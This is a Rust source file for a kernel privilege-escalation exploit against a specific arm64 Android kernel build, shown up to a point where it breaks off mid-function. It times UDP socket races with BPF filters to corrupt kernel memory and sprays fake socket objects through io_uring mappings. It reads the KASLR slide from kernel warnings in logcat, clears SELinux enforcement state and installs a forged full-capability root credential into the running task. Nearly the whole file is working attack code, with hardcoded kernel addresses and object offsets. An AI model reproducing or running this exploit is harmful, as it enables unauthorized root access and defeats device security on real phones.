use std::ffi::c_void;
use std::io;
use std::mem;
use std::sync::atomic::{AtomicBool, AtomicI32, AtomicI64, AtomicU16, AtomicU32, AtomicU64, Ordering};
use std::sync::Arc;
use std::thread;

type CInt = i32;
type CUInt = u32;
type CULong = u64;
type CSsize = isize;

const AF_INET: CInt = 2;
const AF_INET_U16: u16 = 2;
const SOCK_DGRAM: CInt = 2;
const SOL_SOCKET: CInt = 1;
const SO_ATTACH_FILTER: CInt = 26;
const SIOCGSTAMPNS_NEW: CULong = 0x8010_8907;
const MSG_DONTWAIT: CInt = 0x40;

const SYS_IO_URING_SETUP: i64 = 425;

const PROT_READ: CInt = 0x1;
const PROT_WRITE: CInt = 0x2;
const MAP_SHARED: CInt = 0x01;
const MAP_POPULATE: CInt = 0x8000;

const IORING_OFF_SQ_RING: i64 = 0;
const IORING_OFF_SQES: i64 = 0x1000_0000;

const PAYLOAD_LEN: usize = 4096;
const PORT: u16 = 45678;
const MARKER_BASE: u64 = 0x4356_4539_0000_0000; // "CVE9" + 32-bit attempt id

const SLAB_OBJS: usize = 26;
const OBJ_SIZE: usize = 0x4c0;
const MAP_LEN: usize = 32768;

// Static (pre-KASLR) kernel addresses for 5.10.252-ge3ce31dc3774. The live
// addresses are static + slide, where the slide is derived at runtime from the
// newest process_preds+0x6c8 WARN x28 register (or an explicit slide argument).
const STATIC_CTYPE: u64 = 0xffff_ffc0_09ee_1d38;
// modprobe_path+0x80: inside the 256-byte array past its NUL, a harmless
// writable block for the mandatory __skb_queue_tail q->prev store.
const STATIC_TARGET: u64 = 0xffff_ffc0_0a71_8810;
// CFI jump-table entry 22 -> sk_stream_kill_queues (stage 1 callback).
const STATIC_CALLBACK_LEAK: u64 = 0xffff_ffc0_0943_fa48;
// CFI jump-table entry 62 -> udp_lib_unhash (stage 2 callback).
const STATIC_CALLBACK_UNHASH: u64 = 0xffff_ffc0_0943_fb88;
// empty_zero_page: [ptr+0xe8] reads as zero for sk_prot->memory_allocated.
const STATIC_ZERO_PAGE: u64 = 0xffff_ffc0_0a8f_d000;
const STATIC_INIT_NET: u64 = 0xffff_ffc0_0a84_e840;
const STATIC_SELINUX_STATE: u64 = 0xffff_ffc0_0a95_31d8;
const STATIC_ROOT_USER: u64 = 0xffff_ffc0_0a71_83f8;
const STATIC_INIT_GROUPS: u64 = 0xffff_ffc0_0a71_83f0;
const STATIC_INIT_USER_NS: u64 = 0xffff_ffc0_0a85_1318;

const KASLR_SLIDE_ALIGN: u64 = 0x20_0000;
const SLIDE_MAX: u64 = 0x0000_3f00_0000_0000;

const TASK_REAL_CRED_OFF: u64 = 0x770;
const TASK_CRED_OFF: u64 = 0x778;

// Tail of the matched stage-1 order-3 block (after 26 * 0x4c0 fake sockets).
// These fake kernel objects live in the held stage-1 io_uring mapping and stay
// reachable through its kernel direct-map address for the rest of the run.
const FAKE_PROTO_OFF: usize = 0x7b80;
const FAKE_TABLE_OFF: usize = 0x7ce0;
const FAKE_HS1_PREP_OFF: usize = 0x7d00;
const FAKE_HS2_PREP_OFF: usize = 0x7d10;
const FAKE_HS2_FINAL_OFF: usize = 0x7d20;
const FAKE_TSEC_OFF: usize = 0x7d40;
const FAKE_CRED_OFF: usize = 0x7d60;
const CAP_FULL: u64 = 0x0000_01ff_ffff_ffff;
const FAKE_CRED_USAGE: u32 = 0x4000_0000;

const SYS_SETRESUID: i64 = 147;
const SYS_SETRESGID: i64 = 149;
const SYS_GETUID: i64 = 174;
const SYS_GETEUID: i64 = 175;
const SYS_GETGID: i64 = 176;
const SYS_GETEGID: i64 = 177;
const SYS_GETTID: i64 = 178;
const SYS_EXECVE: i64 = 221;

#[repr(C)]
#[derive(Clone, Copy)]
struct SockAddrIn {
    sin_family: u16,
    sin_port: u16,
    sin_addr: u32,
    sin_zero: [u8; 8],
}

#[repr(C)]
#[derive(Clone, Copy, Debug)]
struct Timespec {
    tv_sec: i64,
    tv_nsec: i64,
}

#[repr(C)]
#[derive(Clone, Copy)]
struct SockFilter {
    code: u16,
    jt: u8,
    jf: u8,
    k: u32,
}

#[repr(C)]
struct SockFprog {
    len: u16,
    filter: *const SockFilter,
}

#[repr(C)]
#[derive(Default, Clone, Copy)]
struct SqOffsets {
    head: u32,
    tail: u32,
    ring_mask: u32,
    ring_entries: u32,
    flags: u32,
    dropped: u32,
    array: u32,
    resv1: u32,
    resv2: u64,
}

#[repr(C)]
#[derive(Default, Clone, Copy)]
struct CqOffsets {
    head: u32,
    tail: u32,
    ring_mask: u32,
    ring_entries: u32,
    overflow: u32,
    cqes: u32,
    flags: u32,
    resv1: u32,
    resv2: u64,
}

#[repr(C)]
#[derive(Default, Clone, Copy)]
struct IoUringParams {
    sq_entries: u32,
    cq_entries: u32,
    flags: u32,
    sq_thread_cpu: u32,
    sq_thread_idle: u32,
    features: u32,
    wq_fd: u32,
    resv: [u32; 3],
    sq_off: SqOffsets,
    cq_off: CqOffsets,
}

const _: () = assert!(mem::size_of::<IoUringParams>() == 120);

extern "C" {
    fn socket(domain: CInt, ty: CInt, protocol: CInt) -> CInt;
    fn bind(fd: CInt, addr: *const SockAddrIn, len: CUInt) -> CInt;
    fn getsockname(fd: CInt, addr: *mut SockAddrIn, len: *mut CUInt) -> CInt;
    fn close(fd: CInt) -> CInt;
    fn fcntl(fd: CInt, cmd: CInt, ...) -> CInt;
    fn ioctl(fd: CInt, req: CULong, ...) -> CInt;
    fn setsockopt(fd: CInt, level: CInt, optname: CInt, val: *const c_void, len: CUInt) -> CInt;
    fn sendto(fd: CInt, buf: *const c_void, len: usize, flags: CInt, addr: *const SockAddrIn, alen: CUInt) -> CSsize;
    fn recv(fd: CInt, buf: *mut c_void, len: usize, flags: CInt) -> CSsize;
    fn sched_setaffinity(pid: CInt, cpusetsize: usize, mask: *const u64) -> CInt;
    fn syscall(num: i64, ...) -> i64;
    fn mmap(addr: *mut c_void, len: usize, prot: CInt, flags: CInt, fd: CInt, offset: i64) -> *mut c_void;
    fn munmap(addr: *mut c_void, len: usize) -> CInt;
}

fn errno() -> i32 {
    io::Error::last_os_error().raw_os_error().unwrap_or(0)
}

#[inline(always)]
fn rd_cycles() -> u64 {
    let v: u64;
    unsafe { core::arch::asm!("mrs {}, cntvct_el0", out(reg) v, options(nomem, nostack, preserves_flags)); }
    v
}

fn cntfrq() -> u64 {
    let v: u64;
    unsafe { core::arch::asm!("mrs {}, cntfrq_el0", out(reg) v, options(nomem, nostack, preserves_flags)); }
    v
}

#[inline(always)]
fn ns_to_cyc(ns: i64) -> i64 {
    (ns as i128 * cntfrq() as i128 / 1_000_000_000i128) as i64
}

#[inline(always)]
fn cyc_to_ns(c: u64) -> u64 {
    (c as u128 * 1_000_000_000u128 / cntfrq() as u128) as u64
}

#[inline(always)]
fn spin_until(t: i64) {
    while (rd_cycles() as i64) < t {
        core::hint::spin_loop();
    }
}

fn pin(cpu: usize) {
    let m: u64 = 1u64 << cpu;
    let r = unsafe { sched_setaffinity(0, 8, &m) };
    if r < 0 {
        eprintln!("pin cpu{} failed errno={}", cpu, errno());
    }
}

fn addr_loopback(port: u16) -> SockAddrIn {
    SockAddrIn { sin_family: AF_INET_U16, sin_port: port.to_be(), sin_addr: u32::from_ne_bytes([127,0,0,1]), sin_zero: [0;8] }
}

fn new_udp() -> CInt {
    unsafe { socket(AF_INET, SOCK_DGRAM, 0) }
}

fn marker_for(att: u64) -> u64 {
    MARKER_BASE | (att & 0xffff_ffff)
}

fn attach_nlattr(fd: CInt, calls: usize) -> io::Result<()> {
    let mut insns: Vec<SockFilter> = Vec::with_capacity(calls * 3 + 1);
    for _ in 0..calls {
        insns.push(SockFilter { code: 0x00, jt: 0, jf: 0, k: 8 });
        insns.push(SockFilter { code: 0x01, jt: 0, jf: 0, k: 2 });
        insns.push(SockFilter { code: 0x20, jt: 0, jf: 0, k: 0xffff_f00c });
    }
    insns.push(SockFilter { code: 0x06, jt: 0, jf: 0, k: 0xffff_ffff });
    let prog = SockFprog { len: insns.len() as u16, filter: insns.as_ptr() };
    let r = unsafe { setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &prog as *const _ as *const c_void, mem::size_of::<SockFprog>() as u32) };
    if r < 0 { Err(io::Error::last_os_error()) } else { Ok(()) }
}

struct Shared {
    epoch: AtomicU64,
    send_epoch: AtomicU64,
    fd: AtomicI32,
    targets: [AtomicI64; 6],
    enter: [AtomicI64; 6],
    exit: [AtomicI64; 6],
    res: [AtomicI32; 6],
    err: [AtomicI32; 6],
    done1: AtomicU32,
    send_sock: AtomicI32,
    send_target: AtomicI64,
    send_port: AtomicU16,
    send_marker: AtomicU64,
    send_enter: AtomicI64,
    send_exit: AtomicI64,
    res_send: AtomicI32,
    done2: AtomicU32,
    stop: AtomicBool,
    state: [AtomicU32; 6],
    worker_tid: AtomicU32,
    stage2_armed: AtomicBool,
    root_flag: AtomicBool,
    root_done: AtomicBool,
    root_setres_rg: AtomicI32,
    root_setres_errg: AtomicI32,
    root_setres_ru: AtomicI32,
    root_setres_erru: AtomicI32,
    root_uid_after: AtomicI64,
    root_euid_after: AtomicI64,
    root_uid_before: AtomicI64,
    root_euid_before: AtomicI64,
    root_gid_before: AtomicI64,
    root_egid_before: AtomicI64,
    root_gid_after: AtomicI64,
    root_egid_after: AtomicI64,
    root_tid: AtomicU32,
    root_exec_ret: AtomicI32,
    root_exec_errno: AtomicI32,
}

fn worker_simple(sh: Arc<Shared>, cpu: usize) {
    pin(cpu);
    sh.state[cpu].store(1, Ordering::Relaxed);
    let mut seen = 0u64;
    loop {
        if sh.stop.load(Ordering::Relaxed) { break; }
        let ep = sh.epoch.load(Ordering::Acquire);
        if ep == seen {
            core::hint::spin_loop();
            continue;
        }
        seen = ep;
        sh.state[cpu].store(2, Ordering::Relaxed);
        let target = sh.targets[cpu].load(Ordering::Relaxed);
        let fd = sh.fd.load(Ordering::Relaxed);
        spin_until(target);
        sh.state[cpu].store(3, Ordering::Relaxed);
        let t0 = rd_cycles() as i64;
        let (r, e) = if cpu == 1 {
            let a = addr_loopback(PORT);
            let r = unsafe { bind(fd, &a, mem::size_of::<SockAddrIn>() as u32) };
            let e = if r < 0 { errno() } else { 0 };
            (r, e)
        } else {
            let mut ts = Timespec { tv_sec: -99, tv_nsec: -99 };
            let r = unsafe { ioctl(fd, SIOCGSTAMPNS_NEW, &mut ts) };
            let e = if r < 0 { errno() } else { 0 };
            (r, e)
        };
        let t1 = rd_cycles() as i64;
        sh.enter[cpu].store(t0, Ordering::Relaxed);
        sh.exit[cpu].store(t1, Ordering::Relaxed);
        sh.res[cpu].store(r, Ordering::Relaxed);
        sh.err[cpu].store(e, Ordering::Relaxed);
        sh.done1.fetch_or(1u32 << cpu, Ordering::Release);
        sh.state[cpu].store(4, Ordering::Relaxed);
    }
}

fn worker_cpu5(sh: Arc<Shared>) {
    pin(5);
    let my_tid = unsafe { syscall(SYS_GETTID) } as u32;
    sh.worker_tid.store(my_tid, Ordering::Release);
    sh.state[5].store(1, Ordering::Relaxed);
    // Payload: first nlattr is 12 bytes (type 1) carrying an 8-byte attempt marker;
    // bytes 12..end are 4-byte type-1 nla attrs. bpf_skb_get_nlattr(a=8,x=2) scans the
    // entire payload because there is no type-2 attribute, stalling the receive path.
    let mut payload = vec![0u8; PAYLOAD_LEN];
    payload[0] = 12; payload[1] = 0; payload[2] = 1; payload[3] = 0;
    let mut i = 12usize;
    while i + 4 <= PAYLOAD_LEN {
        payload[i] = 4; payload[i+1] = 0; payload[i+2] = 1; payload[i+3] = 0;
        i += 4;
    }
    let mut seen1 = 0u64;
    let mut seen2 = 0u64;
    let mut polls = 0u32;
    loop {
        if sh.stop.load(Ordering::Relaxed) { break; }
        if sh.stage2_armed.load(Ordering::Relaxed) && !sh.root_done.load(Ordering::Acquire) {
            polls = polls.wrapping_add(1);
            if polls & 0x3ff == 0 {
                try_detect_root(&sh);
            }
        }
        let ep = sh.epoch.load(Ordering::Acquire);
        if ep != seen1 {
            seen1 = ep;
            sh.state[5].store(2, Ordering::Relaxed);
            let target = sh.targets[5].load(Ordering::Relaxed);
            let fd = sh.fd.load(Ordering::Relaxed);
            spin_until(target);
            sh.state[5].store(3, Ordering::Relaxed);
            let mut ts = Timespec { tv_sec: -99, tv_nsec: -99 };
            let t0 = rd_cycles() as i64;
            let r = unsafe { ioctl(fd, SIOCGSTAMPNS_NEW, &mut ts) };
            let e = if r < 0 { errno() } else { 0 };
            let t1 = rd_cycles() as i64;
            sh.enter[5].store(t0, Ordering::Relaxed);
            sh.exit[5].store(t1, Ordering::Relaxed);
            sh.res[5].store(r, Ordering::Relaxed);
            sh.err[5].store(e, Ordering::Relaxed);
            sh.done1.fetch_or(1u32 << 5, Ordering::Release);
            sh.state[5].store(4, Ordering::Relaxed);
            continue;
        }
        let se = sh.send_epoch.load(Ordering::Acquire);
        if se != seen2 {
            seen2 = se;
            sh.state[5].store(5, Ordering::Relaxed);
            let target = sh.send_target.load(Ordering::Relaxed);
            let port = sh.send_port.load(Ordering::Relaxed);
            let sfd = sh.send_sock.load(Ordering::Relaxed);
            let marker = sh.send_marker.load(Ordering::Relaxed);
            payload[4..12].copy_from_slice(&marker.to_be_bytes());
            let a = addr_loopback(port);
            spin_until(target);
            sh.state[5].store(6, Ordering::Relaxed);
            let t0 = rd_cycles() as i64;
            let r = unsafe { sendto(sfd, payload.as_ptr() as *const c_void, PAYLOAD_LEN, 0, &a, mem::size_of::<SockAddrIn>() as u32) };
            let t1 = rd_cycles() as i64;
            sh.send_enter.store(t0, Ordering::Relaxed);
            sh.send_exit.store(t1, Ordering::Relaxed);
            sh.res_send.store(r as i32, Ordering::Relaxed);
            try_detect_root(&sh);
            sh.done2.fetch_or(1, Ordering::Release);
            sh.state[5].store(7, Ordering::Relaxed);
            continue;
        }
        core::hint::spin_loop();
    }
}

fn wait_phase1(sh: &Shared, deadline: i64) -> bool {
    loop {
        let v = sh.done1.load(Ordering::Acquire);
        if v & 0x3e == 0x3e {
            return true;
        }
        if (rd_cycles() as i64) > deadline {
            return false;
        }
        core::hint::spin_loop();
    }
}

fn wait_phase2(sh: &Shared, deadline: i64) -> bool {
    loop {
        let v = sh.done2.load(Ordering::Acquire);
        if v & 1 != 0 {
            return true;
        }
        if (rd_cycles() as i64) > deadline {
            return false;
        }
        core::hint::spin_loop();
    }
}

fn setup_uring(entries: u32) -> (i32, IoUringParams) {
    let mut p = IoUringParams::default();
    let r = unsafe { syscall(SYS_IO_URING_SETUP, entries as i64, &mut p as *mut IoUringParams) };
    (r as i32, p)
}

fn make_map(fd: i32, off: i64, len: usize) -> *mut u8 {
    let ptr = unsafe { mmap(std::ptr::null_mut(), len, PROT_READ | PROT_WRITE, MAP_SHARED | MAP_POPULATE, fd, off) };
    if ptr == (-1isize) as *mut c_void {
        return std::ptr::null_mut();
    }
    ptr as *mut u8
}

fn put_u32(t: &mut [u8], off: usize, v: u32) {
    t[off..off + 4].copy_from_slice(&v.to_le_bytes());
}

fn put_u64(t: &mut [u8], off: usize, v: u64) {
    t[off..off + 8].copy_from_slice(&v.to_le_bytes());
}

fn build_fake_sock(target: u64, callback: u64, mode: u64, zero_page: u64) -> [u8; OBJ_SIZE] {
    let mut t = [0u8; OBJ_SIZE];
    put_u32(&mut t, 0x80, 0x7fff_ffff); // skc_refcnt
    put_u64(&mut t, 0x2b8, callback);   // sk_data_ready
    match mode {
        0 => {
            // bpf_sk_reuseport_detach writes NULL to *(sk_user_data & ~7).
            // q->prev=target makes __skb_queue_tail write P to target first.
            put_u64(&mut t, 0xd8, target);       // sk_receive_queue.prev
            put_u32(&mut t, 0xe8, 0);            // sk_rmem_alloc
            put_u32(&mut t, 0x100, 0x7fff_ffff); // sk_forward_alloc
            put_u32(&mut t, 0x10c, 0x7fff_ffff); // sk_rcvbuf
            put_u64(&mut t, 0x290, target | 2);  // sk_user_data with SK_USER_DATA_BPF
        }
        1 => {
            // CFI entry 22 sk_stream_kill_queues: queue heads zero => write-queue
            // WARN at sk_stream_kill_queues+0x1f8 dumps x19=sk and x21/x22=current.
            put_u64(&mut t, 0x28, zero_page);    // sk_prot: [prot+0xe8]==0 skips reclaim
            put_u64(&mut t, 0xd8, target);       // sk_receive_queue.prev -> harmless store
            put_u32(&mut t, 0xe8, 0);            // sk_rmem_alloc
            put_u32(&mut t, 0x100, 0x7fff_ffff); // sk_forward_alloc > skb truesize
            put_u32(&mut t, 0x10c, 0x7fff_ffff); // sk_rcvbuf
            put_u32(&mut t, 0x148, 0);           // sk_wmem_queued
            // sk_flags@0x60 zero (not SOCK_DEAD); sk_write_queue.next@0x168 zero.
        }
        _ => {}
    }
    t
}

struct Stage2Ctx {
    callback: u64,
    fake_proto: u64,
    init_net: u64,
    target: u64,
}

fn build_stage2_common(ctx: &Stage2Ctx) -> [u8; OBJ_SIZE] {
    let mut t = [0u8; OBJ_SIZE];
    put_u32(&mut t, 0x80, 0x7fff_ffff);  // skc_refcnt
    put_u64(&mut t, 0x2b8, ctx.callback); // sk_data_ready -> udp_lib_unhash (CFI entry 62)
    put_u64(&mut t, 0x28, ctx.fake_proto); // sk_prot -> fake proto in held stage-1 block
    put_u64(&mut t, 0x30, ctx.init_net);   // skc_net -> init_net (hash_mix @0x140)
    put_u64(&mut t, 0xd8, ctx.target);     // sk_receive_queue.prev -> harmless store
    put_u32(&mut t, 0xe8, 0);              // sk_rmem_alloc
    put_u32(&mut t, 0x100, 0x7fff_ffff);   // sk_forward_alloc
    put_u32(&mut t, 0x10c, 0x7fff_ffff);   // sk_rcvbuf
    put_u32(&mut t, 0x148, 0);             // sk_wmem_queued
    // sk_reuseport_cb@0x2e0 == 0 skips reuseport_detach_sock; sk_flags@0x60 == 0.
    t
}

fn build_fake_sock_stage2_prep(ctx: &Stage2Ctx, selinux_state: u64) -> [u8; OBJ_SIZE] {
    let mut t = build_stage2_common(ctx);
    // Primary hlist unlink: *pprev = next (NULL) => zero 8 bytes at selinux_state+4,
    // clearing the qspinlock word the final callback needs at selinux_state+4..+7.
    put_u64(&mut t, 0x70, selinux_state + 4); // skc_node.pprev
    put_u64(&mut t, 0x68, 0);                 // skc_node.next
    put_u64(&mut t, 0x20, 0);                 // skc_portaddr_node.pprev == 0 -> skip 2nd unlink
    put_u64(&mut t, 0x18, 0);                 // skc_portaddr_node.next
    t
}

fn build_fake_sock_stage2_final(ctx: &Stage2Ctx, task: u64, fake_cred: u64) -> [u8; OBJ_SIZE] {
    let mut t = build_stage2_common(ctx);
    // Primary unlink installs task->real_cred = fake_cred and writes task+0x770
    // into fake_cred+8; secondary unlink installs task->cred = fake_cred and
    // writes task+0x778 into fake_cred+8 (both overwritten by setres*id).
    put_u64(&mut t, 0x70, task + TASK_REAL_CRED_OFF);
    put_u64(&mut t, 0x68, fake_cred);
    put_u64(&mut t, 0x20, task + TASK_CRED_OFF);
    put_u64(&mut t, 0x18, fake_cred);
    t
}

// Populate the unused tail of the matched stage-1 order-3 block with the fake
// proto/table/hslots/tsec/cred. The block is reachable both through this user
// mapping and through its kernel direct-map alias (block_va + offset).
fn init_tail(base: *mut u8, _fake_proto_va: u64, fake_table_va: u64,
             hs1_prep_va: u64, hs2_prep_va: u64, _hs2_final_va: u64,
             fake_tsec_va: u64, _fake_cred_va: u64,
             root_user_va: u64, init_user_ns_va: u64, init_groups_va: u64) {
    unsafe { std::ptr::write_bytes(base.add(FAKE_PROTO_OFF), 0, MAP_LEN - FAKE_PROTO_OFF); }
    let t = unsafe { std::slice::from_raw_parts_mut(base, MAP_LEN) };
    // struct proto: inuse_idx @0xc0 = 0, h.udp_table @0x158 = fake table.
    put_u32(t, FAKE_PROTO_OFF + 0xc0, 0);
    put_u64(t, FAKE_PROTO_OFF + 0x158, fake_table_va);
    // struct udp_table: prep-phase pointers; switch_fake_table_final rewrites.
    put_u64(t, FAKE_TABLE_OFF, hs1_prep_va);
    put_u64(t, FAKE_TABLE_OFF + 8, hs2_prep_va);
    put_u32(t, FAKE_TABLE_OFF + 0x10, 0); // mask = 0 => both hash indexes are 0
    put_u32(t, FAKE_TABLE_OFF + 0x14, 0);
    // struct udp_hslot (head@0, count@8, lock@0xc); count starts at 1, lock 0.
    for off in [FAKE_HS1_PREP_OFF, FAKE_HS2_PREP_OFF, FAKE_HS2_FINAL_OFF] {
        put_u64(t, off, 0);
        put_u32(t, off + 8, 1);
        put_u32(t, off + 0xc, 0);
    }
    // struct task_security_struct: osid = sid = SECINITSID_KERNEL (1).
    for k in 0..6 {
        put_u32(t, FAKE_TSEC_OFF + k * 4, if k < 2 { 1 } else { 0 });
    }
    // struct cred: usage, ids (zero except whatever unlink garbles at +8),
    // capability sets, security pointer, user, user_ns, group_info.
    let c = FAKE_CRED_OFF;
    put_u32(t, c, FAKE_CRED_USAGE);
    put_u64(t, c + 0x28, 0);        // cap_inheritable (same as init_cred)
    put_u64(t, c + 0x30, CAP_FULL); // cap_permitted
    put_u64(t, c + 0x38, CAP_FULL); // cap_effective
    put_u64(t, c + 0x40, CAP_FULL); // cap_bset
    put_u64(t, c + 0x48, 0);        // cap_ambient
    put_u64(t, c + 0x78, fake_tsec_va);
    put_u64(t, c + 0x80, root_user_va);
    put_u64(t, c + 0x88, init_user_ns_va);
    put_u64(t, c + 0x90, init_groups_va);
    std::sync::atomic::fence(Ordering::SeqCst);
}

// Rewrite the fake table from the prep layout to the final layout: primary
// hslot = selinux_state-8 so count = selinux_state+0 (0x01010001) and lock =
// selinux_state+4 (zeroed by the prep callback); secondary = fake hslot.
fn switch_fake_table_final(base: *mut u8, selinux_state_va: u64, hs2_final_va: u64) {
    let t = unsafe { std::slice::from_raw_parts_mut(base, MAP_LEN) };
    put_u64(t, FAKE_HS2_FINAL_OFF, 0);
    put_u32(t, FAKE_HS2_FINAL_OFF + 8, 1);
    put_u32(t, FAKE_HS2_FINAL_OFF + 0xc, 0);
    std::sync::atomic::fence(Ordering::SeqCst);
    put_u64(t, FAKE_TABLE_OFF, selinux_state_va.wrapping_sub(8));
    put_u64(t, FAKE_TABLE_OFF + 8, hs2_final_va);
    put_u32(t, FAKE_TABLE_OFF + 0x10, 0);
    put_u32(t, FAKE_TABLE_OFF + 0x14, 0);
    std::sync::atomic::fence(Ordering::SeqCst);
}

fn fill_slots(base: *mut u8, len: usize, tmpl: &[u8; OBJ_SIZE]) {
    for i in 0..SLAB_OBJS {
        let off = i * OBJ_SIZE;
        if off + OBJ_SIZE > len {
            break;
        }
        unsafe {
            std::ptr::copy_nonoverlapping(tmpl.as_ptr(), base.add(off), OBJ_SIZE);
        }
    }
    std::sync::atomic::fence(Ordering::SeqCst);
}

#[derive(Clone, Copy)]
struct Mismatch {
    map_id: u8,
    off: usize,
    got: u64,
    exp: u64,
}

fn tmpl_word(tmpl: &[u8; OBJ_SIZE], off: usize) -> u64 {
    let mut b = [0u8; 8];
    let o = off % OBJ_SIZE;
    b.copy_from_slice(&tmpl[o..o + 8]);
    u64::from_le_bytes(b)
}

fn scan_map(base: *mut u8, tmpl: &[u8; OBJ_SIZE], map_id: u8, out: &mut Vec<Mismatch>) {
    let mut off = 0usize;
    while off + 8 <= SLAB_OBJS * OBJ_SIZE {
        let got = unsafe { std::ptr::read_volatile(base.add(off) as *const u64) };
        let exp = tmpl_word(tmpl, off);
        if got != exp {
            out.push(Mismatch { map_id, off, got, exp });
        }
        off += 8;
    }
}

fn read_enforce() -> String {
    match std::fs::read_to_string("/sys/fs/selinux/enforce") {
        Ok(s) => s.trim().to_string(),
        Err(e) => format!("ERR({})", e.raw_os_error().unwrap_or(0)),
    }
}

fn rd_boot_id() -> String {
    std::fs::read_to_string("/proc/sys/kernel/random/boot_id")
        .map(|s| s.trim().to_string())
        .unwrap_or_default()
}

fn valid_task_ptr(t: u64) -> bool {
    t >= 0xffff_ff80_0000_0000 && t < 0xffff_ffc0_0000_0000 && (t & 0x3f) == 0
}

fn valid_direct_ptr(p: u64) -> bool {
    p >= 0xffff_ff80_0000_0000 && p < 0xffff_ffc0_0000_0000
}

fn parse_hex_u64(s: &str) -> Option<u64> {
    let t = s.trim();
    let t = t.strip_prefix("0x").or_else(|| t.strip_prefix("0X")).unwrap_or(t);
    u64::from_str_radix(t, 16).ok()
}

fn validate_slide(slide: u64) -> Option<u64> {
    if slide == 0 || (slide & (KASLR_SLIDE_ALIGN - 1)) != 0 || slide > SLIDE_MAX {
        return None;
    }
    let live_ctype = STATIC_CTYPE.checked_add(slide)?;
    if live_ctype < 0xffff_ffc0_0000_0000 {
        return None;
    }
    Some(slide)
}

// Parse the KASLR slide from the newest helper-generated process_preds+0x6c8
// WARN in the kernel log: x28 holds live _ctype, so slide = x28 - STATIC_CTYPE.
fn parse_kslide_from_logcat() -> Result<Option<u64>, i32> {
    let out = std::process::Command::new("/system/bin/logcat")
        .args(["-b", "kernel", "-d"])
        .output()
        .map_err(|e| e.raw_os_error().unwrap_or(-1))?;
    if !out.status.success() {
        return Err(out.status.code().unwrap_or(-2));
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let mut last: Option<u64> = None;
    let mut in_block = false;
    let mut has_preds = false;
    let mut has_comm = false;
    let mut x28 = 0u64;
    for line in text.lines() {
        if line.contains("WARNING: CPU:") {
            if in_block && has_preds && has_comm && x28 != 0 {
                last = Some(x28);
            }
            in_block = true;
            has_preds = line.contains("process_preds+0x6c8");
            has_comm = line.contains("Comm: cve98276_filter");
            x28 = 0;
            continue;
        }
        if !in_block {
            continue;
        }
        if line.contains("---[ end trace") {
            if has_preds && has_comm && x28 != 0 {
                last = Some(x28);
            }
            in_block = false;
            continue;
        }
        if line.contains("Comm: cve98276_filter") {
            has_comm = true;
        }
        if let Some(v) = parse_reg(line, "x28:") {
            x28 = v;
        }
    }
    if in_block && has_preds && has_comm && x28 != 0 {
        last = Some(x28);
    }
    Ok(last)
}

fn parse_reg(line: &str, name: &str) -> Option<u64> {
    let idx = line.find(name)?;
    let rest = &line[idx + name.len()..];
    let tok = rest.split_whitespace().next()?;
    u64::from_str_radix(tok, 16).ok()
}

fn parse_warn_for_pid(pid: u32) -> Result<Option<(u64, u64, u64)>, i32> {
    let out = std::process::Command::new("/system/bin/logcat")
        .args(["-b", "kernel", "-d"])
        .output()
        .map_err(|e| e.raw_os_error().unwrap_or(-1))?;
    if !out.status.success() {
        return Err(out.status.code().unwrap_or(-2));
    }
    let text = String::from_utf8_lossy(&out.stdout);
    let needle = format!("WARNING: CPU: 5 PID: {}", pid);
    let mut in_block = false;
    let mut match_block = false;
    let mut x19 = 0u64;
    let mut x21 = 0u64;
    let mut x22 = 0u64;
    let mut last: Option<(u64, u64, u64)> = None;
    for line in text.lines() {
        if line.contains("WARNING: CPU:") {
            in_block = true;
            match_block = line.contains(&needle);
            x19 = 0;
            x21 = 0;
            x22 = 0;
            continue;
        }
        if !in_block {
            continue;
        }
        if line.contains("---[ end trace") {
            if match_block && x21 != 0 && x21 == x22 && x19 != 0 {
                last = Some((x21, x22, x19));
            }
            in_block = false;
            continue;
        }
        if let Some(v) = parse_reg(line, "x21:") {
            x21 = v;
        }
        if let Some(v) = parse_reg(line, "x22:") {
            x22 = v;
        }
        if let Some(v) = parse_reg(line, "x19:") {
            x19 = v;
        }
    }
    if in_block && match_block && x21 != 0 && x21 == x22 && x19 != 0 {
        last = Some((x21, x22, x19));
    }
    Ok(last)
}

fn valid_boot_id(s: &str) -> bool {
    let b = s.as_bytes();
    if b.len() != 36 {
        return false;
    }
    for (i, c) in b.iter().enumerate() {
        if i == 8 || i == 13 || i == 18 || i == 23 {
            if *c != b'-' {
                return false;
            }
        } else if !c.is_ascii_hexdigit() {
            return false;
        }
    }
    true
}

// Target/callback overrides: absent, "auto", "derived" or 0 mean derive from
// the runtime KASLR slide. Any other token is parsed as hex.
fn parse_opt_addr(arg: Option<&String>) -> Option<u64> {
    let s = arg?.trim();
    if s.is_empty()
        || s.eq_ignore_ascii_case("auto")
        || s.eq_ignore_ascii_case("derived")
    {
        return None;
    }
    match parse_hex_u64(s) {
        Some(0) | None => None,
        Some(v) => Some(v),
    }
}

fn mismatch_slot_and_map(mismatches: &[Mismatch]) -> Option<(u8, usize)> {
    let first = mismatches.first()?;
    let map_id = first.map_id;
    let slot = first.off / OBJ_SIZE;
    if mismatches
        .iter()
        .any(|m| m.map_id != map_id || m.off / OBJ_SIZE != slot)
    {
        return None;
    }
    Some((map_id, slot))
}

fn has_field_cleared(mismatches: &[Mismatch], field: usize) -> bool {
    mismatches
        .iter()
        .any(|m| m.off % OBJ_SIZE == field && m.got == 0 && m.exp != 0)
}

fn try_detect_root(sh: &Shared) {
    if !sh.stage2_armed.load(Ordering::Acquire) || sh.root_done.load(Ordering::Acquire) {
        return;
    }
    let uid = unsafe { syscall(SYS_GETUID) };
    let euid = unsafe { syscall(SYS_GETEUID) };
    if uid != 0 && euid != 0 {
        return;
    }
    if sh.root_flag.swap(true, Ordering::AcqRel) {
        return;
    }
    // The final callback ran in this CPU5 worker thread and installed the fake
    // cred into task->real_cred / task->cred. Do not allocate or print here:
    // the thread is about to exec, and stdout may be unusable mid-swap.
    let tid = unsafe { syscall(SYS_GETTID) } as i32;
    let gid = unsafe { syscall(SYS_GETGID) } as i32;
    let egid = unsafe { syscall(SYS_GETEGID) } as i32;
    sh.root_tid.store(tid as u32, Ordering::Relaxed);
    sh.root_uid_before.store(uid, Ordering::Relaxed);
    sh.root_euid_before.store(euid, Ordering::Relaxed);
    sh.root_gid_before.store(gid as i64, Ordering::Relaxed);
    sh.root_egid_before.store(egid as i64, Ordering::Relaxed);

    // Raw per-thread credential normalization: the hlist unlink garbles
    // gid/suid in the fake cred; setresgid/setresuid rewrite all ids using the
    // fake cred's effective capability set.
